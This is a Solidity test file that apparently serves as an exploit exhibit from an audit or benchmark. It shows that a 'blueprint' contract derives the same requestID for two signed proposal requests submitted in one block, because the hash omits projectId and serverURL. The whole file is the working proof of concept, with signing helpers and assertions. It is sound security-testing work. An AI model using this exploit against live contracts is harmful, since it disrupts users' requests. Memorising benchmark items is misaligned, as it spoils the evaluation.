// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        bytes32 p1 = bytes32(uint256(1));
        bytes32 p2 = bytes32(uint256(2));
        string memory rec = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory url1 = "https://api1.crestal.network";
        string memory url2 = "https://api2.crestal.network";

        // victim (signer) produces two legitimate signatures for two distinct
        // projects / server URLs; only the relayer submits them
        bytes memory sig1 = _sign(pk, p1, rec, url1);
        bytes memory sig2 = _sign(pk, p2, rec, url2);

        uint256 before = blueprint.totalProposalRequest();

        // relayer submits both signed requests inside the same block
        vm.startPrank(address(0xBEEF));
        bytes32 r1 = blueprint.createProjectIDAndProposalRequestWithSig(p1, rec, url1, sig1);
        bytes32 r2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, rec, url2, sig2);
        vm.stopPrank();

        // 1) the two distinct requests collide on the same requestID
        assertEq(r1, r2, "expected requestID collision");

        // 2) root cause: salt hash omits projectId and serverURL entirely
        bytes32 expected = keccak256(abi.encodePacked(block.timestamp, signer, bytes(rec), block.chainid));
        assertEq(r1, expected, "requestID omits projectId/serverURL");

        // 3) two distinct projects now share one requestID -> backend cannot
        //    distinguish them, one of the two requests is untrackable/lost
        (, bytes32 prop1,) = blueprint.getProjectInfo(p1);
        (, bytes32 prop2,) = blueprint.getProjectInfo(p2);
        assertEq(prop1, r1, "p1 proposal id");
        assertEq(prop2, r1, "p2 aliased to the same requestID");

        // 4) the second submission overwrote the signer's latest-request pointer
        assertEq(blueprint.getLatestProposalRequestID(signer), r1, "latest pointer overwritten/aliased");

        // 5) protocol counted two requests, but only one distinct requestID
        //    exists on-chain: one request can never be independently resolved
        assertEq(blueprint.totalProposalRequest(), before + 2, "two requests were counted");
        assertTrue(r1 != 0, "requestID must be nonzero");
    }

    function _sign(uint256 pk, bytes32 pid, string memory rec, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
